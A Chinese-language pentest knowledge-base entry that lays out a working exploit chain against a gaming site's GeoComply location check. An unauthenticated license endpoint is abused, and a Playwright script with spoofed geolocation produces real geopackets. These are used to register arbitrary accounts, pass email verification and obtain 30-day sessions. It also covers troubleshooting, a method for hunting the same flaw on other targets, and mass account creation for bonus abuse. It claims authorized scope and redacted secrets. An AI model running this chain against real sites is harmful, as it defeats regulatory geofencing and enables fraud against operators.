# GeoComply license 未授权泄露 → 自造真实 geopacket 绕过位置校验 → 注册 → 邮箱验证 → 正式会话

关联条目：同目标同接口的"前端硬编码测试用户名名单"绕过（kb id 895）。两条根因不同：
- id 895：服务端信任前端测试名单，**不需要**任何位置凭证；
- 本条目：license 接口缺鉴权，攻击者可拿到**真实**位置凭证，对任何用户名通用，并能一路走到正式玩家会话。

## 适用面 / 前置条件
- 无需账号、会话、Cookie、Token。
- 需要能访问目标站点，且出口 IP 位于目标允许的司法辖区（本例为美国；GeoComply 的 packet 与出口 IP 国别强相关，出口不对会得到 4017）。
- 需要 Python + Playwright + Chromium（或任何能跑官方 HTML5 SDK 的真实浏览器上下文）。不能用 curl 直接拼包——包由 SDK 与服务端多轮交互生成。
- 需要至少一个可控邮箱（实测 mail.tm 临时邮箱可用）用于收验证信。

## Step 0：确认门禁存在（基线）
```
POST /api/auth/sign-up HTTP/2
Host: <target>
Content-Type: application/json

{"username":"probe<ts>","password":"<满足复杂度>","email":"probe<ts>@example.com"}
```
预期 → `HTTP 400 {"errors":{"statusCode":400,"error":"GeoComplyPacketRequired","code":4016}}`

随手塞个垃圾包，确认不是"随便什么头都过"：
```
x-geo-packet: eyJ0ZXN0IjoxfQ==
```
预期 → `HTTP 403 {"error":"GeoComplyLocationFailed","code":4017}`

## Step 1：未授权取 GeoComply 客户端 license
```
GET /api/geocomply/license HTTP/1.1
Host: <target>
```
实测 → `HTTP 200`
```json
{"data":{"license":"eyJleHBpcmVzIjoxNzk0MDMzMDUwLCJha2V5IjoiPDRrZXk+Iiwi...<REDACTED 完整 license>"}}
```
license 是 base64(JSON)，解码后含以下字段（值已脱敏，复现时以接口实时返回为准）：
```json
{
  "expires": <unix ts>,
  "akey": "<REDACTED 厂商产品 key>",
  "host": {"url": "https://<region>-es.geocomply.com/configuration"},
  "auth": "<REDACTED 授权票据>",
  ... 可能还含 customerId / policy 等
}
```
该接口不需要任何身份，直接把"能被 GeoComply 服务端认可的客户端身份"发给了匿名访问者——这是整条链的根因。
注意 expires 通常很短，且不会因 ip 变化而失效，但 packet 会。

## Step 2：用官方 SDK + 伪造 geolocation 换取真实 geopacket
关键点：必须在**真实页面上下文**里跑（同源、有 CSP/CORS 放行），并用伪造坐标喂给 SDK。
注册用 REASON_CODE.REGISTRATION，登录用 REASON_CODE.LOGIN，**两次各要重新 request()** 生成新包（旧包重放会 4017）。

```python
# sdk_probe.py（要点版）
import asyncio, hashlib, json, re
from playwright.async_api import async_playwright

TARGET = "https://<target>"
LAT, LON = 32.7767, -96.7970        # 任意"合规司法辖区"内坐标
USERNAME = "geo-probe-001"
USER_ID = hashlib.sha256(USERNAME.encode()).hexdigest()

async def main(license_str: str):
    async with async_playwright() as p:
        b = await p.chromium.launch()
        ctx = await b.new_context(
            geolocation={"latitude": LAT, "longitude": LON, "accuracy": 15},
            permissions=["geolocation"],
            locale="en-US",
            timezone_id="America/Chicago",   # 与坐标一致更稳
        )
        page = await ctx.new_page()
        await page.goto(TARGET, wait_until="domcontentloaded")
        await page.wait_for_function("window.GcHtml5 !== undefined", timeout=30000)

        packet = await page.evaluate(
            """async ([lic, uid]) => {
                const client = window.GcHtml5.createClient();
                client.setLicense(lic);
                client.setUserId(uid);
                client.setReasonCode(client.REASON_CODE.REGISTRATION);
                client.setReason('Registration');
                return await new Promise((res, rej) => {
                    client.events.on('success', p => res(p));
                    client.events.on('error',   e => rej(new Error(JSON.stringify(e))));
                    client.request();
                });
            }""",
            [license_str, USER_ID],
        )
        print(json.dumps({"packet": packet, "len": len(packet)}))

if __name__ == "__main__":
    asyncio.run(main(open("license.txt").read().strip()))
```
说明：
- `setUserId` 传 sha256 十六进制串即可（SDK 期望非明文标识）；**必须与后续注册/登录的用户名一致**（sha256(username)），否则包与账号绑定失败。
- SDK 内部网络序（可用于排查卡点）：
  1. `POST https://<region>-es.geocomply.com/configuration?plain=1&detectip=1`（XML `conf_req`，auth 来自 license.auth）
  2. `POST https://risksentry.prod.geocomply.com/risksentry/configuration`
  3. `POST https://<region>-es.geocomply.com/enh-engine.php?s=2&detectip=1`
- 成功事件返回 base64 geopacket（本目标实测 1964 字节）。
- **packet 时效极短**，生成后立刻用于 Step 3/5。

## Step 3：带包注册任意用户名
```
POST /api/auth/sign-up HTTP/2
Host: <target>
Content-Type: application/json
x-geo-packet: <Step 2 的 base64 packet>

{"username":"arb<ts>","password":"<满足复杂度>","email":"arb<ts>@example.com"}
```
实测（finding 380，2026-11-07）→ `HTTP 200`
```json
{"data":{"user":{"userId":13714,"username":"arb<ts>","email":"arb<ts>@example.com",
  "isEmailVerified":false,
  "userWallet":[{"currencyCode":"GC"},{"currencyCode":"PSC"},{"currencyCode":"RSC"}]}},
 "errors":[]}
```
userId 为真实自增 ID、钱包行同时落库 → 账号是业务库里真实存在的账户。

## Step 4：自控邮箱收验证信 → 换取正式 30 天会话
1. 用自控邮箱（实测 mail.tm 建临时箱）收 no-reply@<target> 发来的验证信，链接里带 `emailToken=<JWT>`。
2. 直接打：
```
GET /api/auth/verify-email?emailToken=<邮箱里的 JWT> HTTP/2
Host: <target>
```
实测 →
```
HTTP/2 200
{"data":{"success":true,"link":"https://<target>/login?emailVerified=true"}}

Set-Cookie: access-token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.<payload>.sig; auth=1
```
access-token 为 HS256 JWT，payload 含 `{userId, username, type:"login", iat, exp}`，exp-iat = 30 天。此步本身不需要 x-geo-packet。

## Step 5：登录（登录侧位置门禁同样要包）
```
POST /api/auth/login HTTP/2
Host: <target>
Content-Type: application/json
x-geo-packet: <重新生成的 packet（sha256(username) 同一账号）>

{"username":"arb<ts>","password":"<注册时口令>"}
```
实测 →
```json
{"data":{"user":{"userId":13714,"username":"arb<ts>","isEmailVerified":true,...},
         "geoTiming":{"geolocateIn":1200,"bufferTime":35}},"errors":[]}
```
若登录侧不带包/包过期 → 同样落到 4016/4017。

## Step 6：会话可用性验证（闭环判据）
```
GET /api/proxy/user HTTP/2
Host: <target>
Cookie: access-token=<Step 4 或 5 下发的 token>; auth=1
```
实测 →
```json
{"data":{"userId":13714,"username":"arb<ts>",
  "userWallet":[{"balance":"0.00","currencyCode":"RSC"},
                {"balance":"50000.00","currencyCode":"GC"},
                {"balance":"1.00","currencyCode":"PSC"}],
  "userDetails":{"veriffStatus":null,...}}}
```
能读到该账号完整钱包 = 会话是真实业务会话，可继续访问需登录态的接口面。

## 判据速查
| 响应 | 含义 |
|---|---|
| 200 + data.user.userId | 注册绕过成立，账号真实落库 |
| 400 code=4016 GeoComplyPacketRequired | 没带 x-geo-packet |
| 403 code=4017 GeoComplyLocationFailed | 带了包但 GeoComply 侧不认：packet 过期/重放、出口 IP 国别不符、坐标与 IP 冲突、setUserId 与用户名不一致 |
| verify-email 200 success:true | 邮箱验证通过；Set-Cookie 有 access-token 即拿到会话 |
| login 200 且 isEmailVerified=true | 该账号已完成验证，可正常登录 |
| /api/proxy/user 200 且含 userWallet | 会话真实可用（闭环成立） |
| 400 其它 | 口令复杂度 / 邮箱格式 / 用户名已存在，与位置校验无关 |

## 常见失败原因
- 出口 IP 不在 license 允许的国家 → 4017。license 与 **IP 国别**强绑，光改 geolocation 不够。
- 在 `file://` 或空白页里跑 SDK → CORS/CSP 或域名校验失败；必须在目标站点页面上下文。
- license 已过期（`expires` 很短）→ 重新 GET `/api/geocomply/license`。
- SDK 未就绪就调用 → `window.GcHtml5` 未定义，需 `wait_for_function`；SDK 脚本一般从厂商 CDN（stg-cdn.geocomply.com/<ver>/gc-html5.js）加载，需能访问该 CDN。
- 复用上一个 packet 再发一次（注册后再拿去登录）→ 4017；每个动作重新 `request()`。
- setUserId 与注册用户名不匹配 → 包虽生成但业务侧不认。

## 边界 / 增量（别把它当成出金）
- 本条闭环到"真实可登录的玩家会话"，不等同于出金。实测该账号 RSC（可提现币种）余额为 0，提现仍被业务余额闸门拦截（code=3002）；要打到资金面还得另找入金/赠送/风控缺口。
- 绕过的只是**位置合规校验**，邮箱验证仍是真实验证——所以必须用自控邮箱，不能省。

## 同类目标排查手法
1. 注册/登录处出现 4016/4017 这类业务码 → 说明接了 GeoComply/GeoFence 类厂商。
2. 抓前端对 `/api/geocomply/license`、`/api/geo/*`、`/license` 的请求，去掉 Cookie/Token 重放，看是否匿名 200 —— license 泄露是最常见的通杀点。
3. 拿到 license 后用官方 SDK 按上文跑一遍，伪造到目标允许的辖区坐标，注意 setUserId 与目标账号名的派生关系（常见 sha256）。
4. 用返回的 packet 打注册/登录，配合基线/垃圾包两组对照，证明放行由真实凭证造成。
5. 注册后走完邮箱验证链，再用带 Cookie 的 `/api/proxy/user`、`/me`、`/wallet` 验证会话真实性并读取额度/状态。

## 影响面
位置合规校验（KYC/地域限制）实质失效，可批量生成真实账号并取得 30 天有效会话，用于套取注册奖励、占位、探测资金面接口；亦可用于对已存在用户名做登录侧位置校验绕过（若口令可得）。

## 备注
- 所有测试账号为自建，未改动他人数据；属于授权范围（task#55）。
- 本条目不含任何真实口令、完整 license、geopacket 或 JWT 原文（均已脱敏/示例化）。
